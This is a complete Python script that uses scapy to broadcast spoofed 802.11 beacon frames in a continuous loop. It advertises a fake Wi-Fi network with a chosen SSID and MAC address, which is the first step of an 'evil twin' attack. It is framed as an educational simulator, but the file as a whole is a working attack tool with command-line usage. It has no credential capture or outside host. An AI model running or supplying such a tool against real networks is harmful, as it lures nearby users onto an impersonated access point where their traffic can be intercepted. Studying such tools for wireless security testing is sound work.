#!/usr/bin/env python3

"""
Evil Twin Access Point Simulator
================================

Description:
This script broadcasts 802.11 beacon frames to create a fake Wi-Fi hotspot,
simulating an "Evil Twin" attack for educational and testing purposes.
It requires root privileges to run and uses the scapy library.

Usage:
sudo python3 evil_twin.py -i <interface> -s <ssid> -b <bssid>
"""

import argparse
import logging
import sys
from typing import Optional

# Prevent scapy from printing warnings on import if IPv6 routes are missing
logging.getLogger("scapy.runtime").setLevel(logging.ERROR)
try:
    from scapy.all import Dot11, Dot11Beacon, Dot11Elt, RadioTap, sendp
except ImportError:
    print("Error: The 'scapy' library is not installed. Run 'pip install scapy'.", file=sys.stderr)
    sys.exit(1)

# Configure script logging
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    datefmt="%Y-%m-%d %H:%M:%S"
)
logger = logging.getLogger(__name__)

def parse_args() -> argparse.Namespace:
    """Parses command-line arguments."""
    parser = argparse.ArgumentParser(description="Broadcast fake 802.11 beacon frames.")
    parser.add_argument(
        "-i", "--interface",
        type=str,
        default="en0",
        help="Network interface to use (must support monitor mode or frame injection on your OS)."
    )
    parser.add_argument(
        "-s", "--ssid",
        type=str,
        default="FINISTERRA_5G",
        help="The SSID (name) of the fake Wi-Fi network."
    )
    parser.add_argument(
        "-b", "--bssid",
        type=str,
        default="00:11:22:33:44:55",
        help="A fake BSSID (MAC address) for the access point."
    )
    parser.add_argument(
        "-t", "--interval",
        type=float,
        default=0.1,
        help="Time interval between beacon broadcasts in seconds (default: 0.1)."
    )
    return parser.parse_args()

def construct_beacon_frame(ssid: str, bssid: str) -> RadioTap:
    """
    Constructs an 802.11 beacon frame.

    Args:
        ssid: The name of the network.
        bssid: The MAC address of the access point.

    Returns:
        The constructed RadioTap packet containing the beacon frame.
    """
    # 802.11 Beacon frame (Management Frame, subtype 8)
    dot11 = Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff", addr2=bssid, addr3=bssid)

    # Beacon layer (Infrastructure mode)
    beacon = Dot11Beacon()

    # Information Element for the SSID
    essid = Dot11Elt(ID="SSID", info=ssid, len=len(ssid))

    # Stack the layers
    return RadioTap() / dot11 / beacon / essid

def main() -> None:
    """Main execution function."""
    args = parse_args()

    frame = construct_beacon_frame(args.ssid, args.bssid)

    logger.info(f"Interface : {args.interface}")
    logger.info(f"SSID      : '{args.ssid}'")
    logger.info(f"BSSID     : {args.bssid}")
    logger.info(f"Interval  : {args.interval}s")
    logger.info("Broadcasting beacon frames... Press Ctrl+C to stop.")

    try:
        # sendp sends packets at Layer 2. loop=1 sends indefinitely.
        sendp(frame, iface=args.interface, inter=args.interval, loop=1, verbose=0)
    except PermissionError:
        logger.error("Permission denied. Ensure you are running the script with sudo privileges.")
    except KeyboardInterrupt:
        logger.info("\nBroadcast stopped by user.")
    except OSError as e:
        logger.error(f"Network error: {e}. Check if the interface '{args.interface}' exists and supports frame injection.")
    except Exception as e:
        logger.error(f"An unexpected error occurred: {e}")
        logger.error("Ensure you are running the script with sudo privileges.")

if __name__ == "__main__":
    main()
